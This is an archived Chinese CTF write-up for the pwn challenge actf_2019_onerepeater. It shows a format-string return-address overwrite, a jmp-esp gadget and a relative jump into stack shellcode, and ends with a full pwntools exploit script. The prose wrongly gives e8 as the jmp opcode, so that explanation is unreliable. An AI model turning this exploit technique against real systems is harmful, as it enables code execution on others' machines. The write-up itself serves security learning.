---
title: actf_2019_onerepeater writeup
author: xia0ji233
blog_name: xia0ji233's blog
blog_url: https://xia0ji233.pro/
source_url: https://xia0ji233.pro/2022/02/02/actf_2019_onerepeater%20writeup
published_at: '2022-02-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: buu刷题记录，actf_2019_onerepeater
license: 版权归原作者所有
content_hash: sha256:19cab4af436e752a7a86a4d4c97291e260ed6b93153f11c1fa64892e6db45623
---

> **原文标题**：actf_2019_onerepeater writeup
> **作者 / 博客**：xia0ji233（[xia0ji233's blog](https://xia0ji233.pro/)）
> **原文链接**：<https://xia0ji233.pro/2022/02/02/actf_2019_onerepeater%20writeup>
> **发布日期**：2022-02-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

buu刷题记录，[actf_2019_onerepeater](https://buuoj.cn/challenges#actf_2019_onerepeater)

## 分析

拿到elf文件`checksec`一波，无任何保护，栈可执行，那么多半是要把程序流劫持到栈上执行`shellcode`了，拖进ida里面。

![](https://xia0ji233.pro/actf_2019_onerepeater%20writeup/1.png)

逻辑比较简单，菜单题，然后选项2是明显的格式化字符串漏洞，1选项就是读入`0x400`字节的数据。首先找到`jmp esp`的`gadget`。

![](https://xia0ji233.pro/actf_2019_onerepeater%20writeup/2.png)

有就很好办了，利用格式化字符串改掉返回地址为这个gadget，然后再在后面写一个跳板指令跳到缓冲区内，只要在退出之前把缓冲区写上shellcode就可以很快`get shell`了。

先通过测试偏移，发现buf在格式化字符串函数的第16个参数。

![](https://xia0ji233.pro/actf_2019_onerepeater%20writeup/3.png)

那么我们先把返回地址劫持了再说，经过调试发现返回地址在buf+0x41c的位置上。

写出部分exp

```python
jmp_esp=0x08048907# : jmp esp
for i in range(4):
    byte=jmp_esp&0xff
    jmp_esp>>=8
    p.sendlineafter(b'Exit',b'1')
    p.recvline()
    x=p.recvline()
    stack=int(x,16)
    success('stack:'+hex(stack))
    payload=(b'%'+str(byte).encode()+b'c%24$hhn').ljust(0x20,b'\0')+p32(stack+0x41c+i)
#print(payload)
#print(hex(len(payload)))
    p.send(payload)

    p.sendlineafter(b'Exit',b'2')
```

## 部分汇编知识

这里需要讲一讲汇编的知识了，因为我们在`jmp esp`的时候`esp`是指向我们返回地址的后面一格，所以`eip`等会会指向`ret_addr+4`的位置上，那么这个位置我们写些什么呢，当然直接写`shellcode`是肯定没问题的，实际操作也不会太难，一个循环解决，但是当复杂起来的时候这个就有点难，所以再需要一个跳板指令执行`jmp buf`，这里我们讲讲`jmp`的实现，`jmp`的编码是`5`个字节，其实有分大跳小跳，小跳只要两个字节，但是只能跳前后`0x7f`以内的位置。这里要跳到`buf`显然要用大跳了，大跳的编码是`e8` 后面跟上小端的`int`字节序。这个`int`字节呢代表偏移。

平时我们看到的`jmp 0x400689`这些实际编码都不是这样子编码

```
e8 89 06 40 00
```

而是会根据这个指令所处的位置，然后计算下一条指令到我要跳转的指令位置的数值作为jmp的参数。

举个例子，假如这个jmp 0x400689所处的位置是0x400500。那么它的编码将是

0x400689-(0x400500+5)=0x134

```
e8 34 01 00 00
```

这样子得到的。

如果是往低地址跳那就用负数表示。

这里呢我们要往`buf`跳，也就是低地址跳转，那么我们指令的位置是`buf+0x420`，所以得到偏移`0x425`，因为指令长度占了五个，跳转的起始位置是执行完这个指令的下一个位置。

取负数得到`0xfffffbdb`。

我们就得到了跳板指令的编码

```
e8 db fb ff ff
```

同样在下方部署这些字节。

```python
shellcode=b'\xe9\xdb\xfb\xff\xff'
for i in range(5):
    w=shellcode[i]
    print(type(w))
    p.sendlineafter(b'Exit',b'1')
    p.recvline()
    x=p.recvline()
    stack=int(x,16)
    success('stack:'+hex(stack))
    payload=(b'%'+str(w).encode()+b'c%24$hhn').ljust(0x20,b'\0')+p32(stack+0x420+i)
    p.send(payload)
    p.sendlineafter(b'Exit',b'2')
```

那么最后指令就会跳转到`buf`上，在选择3之前在`buf`上填一遍`shellcode`就完事了

```python
p.sendlineafter('Exit',b'1')
p.recvline()
p.recvline()
p.send(asm(shellcraft.sh()))

p.sendlineafter('Exit',b'3')
gdb.attach(p,'b *0x80486FA\nb *0x80487C6')
p.interactive()
```

## 运行结果

![](https://xia0ji233.pro/actf_2019_onerepeater%20writeup/4.png)

可以看到通过两次跳转，程序成功执行到了`shellcode`，然后就愉快的`cat flag` 吧

### exp

```python
from pwn import *
context.log_level='debug'
context.arch='i386'
def conn(x,file_name,port=9999):
    if x:
        p=process(file_name)
        libc=ELF('./libc/libc-2.23-64.so')
    else:
        p=remote('node4.buuoj.cn',port)
        libc=ELF('./libc/libc-2.23-buu64.so')
    return ELF(file_name),libc,p

elf,libc,p=conn(1,'./ACTF_2019_OneRepeater',port=26602)

jmp_esp=0x08048907# : jmp esp
for i in range(4):
    byte=jmp_esp&0xff
    jmp_esp>>=8
    p.sendlineafter(b'Exit',b'1')
    p.recvline()
    x=p.recvline()
    stack=int(x,16)
    success('stack:'+hex(stack))
    payload=(b'%'+str(byte).encode()+b'c%24$hhn').ljust(0x20,b'\0')+p32(stack+0x41c+i)
#print(payload)
#print(hex(len(payload)))
    p.send(payload)

    p.sendlineafter(b'Exit',b'2')

shellcode=b'\xe9\xdb\xfb\xff\xff'
for i in range(5):
    w=shellcode[i]
    print(type(w))
    p.sendlineafter(b'Exit',b'1')
    p.recvline()
    x=p.recvline()
    stack=int(x,16)
    success('stack:'+hex(stack))
    payload=(b'%'+str(w).encode()+b'c%24$hhn').ljust(0x20,b'\0')+p32(stack+0x420+i)
    p.send(payload)
    p.sendlineafter(b'Exit',b'2')

p.sendlineafter('Exit',b'1')
p.recvline()
p.recvline()
p.send(asm(shellcraft.sh()))

#p.sendlineafter('Exit',b'3')

#print(shellcraft.sh())

gdb.attach(p,'b *0x80486FA\nb *0x80487C6')
p.interactive()
```
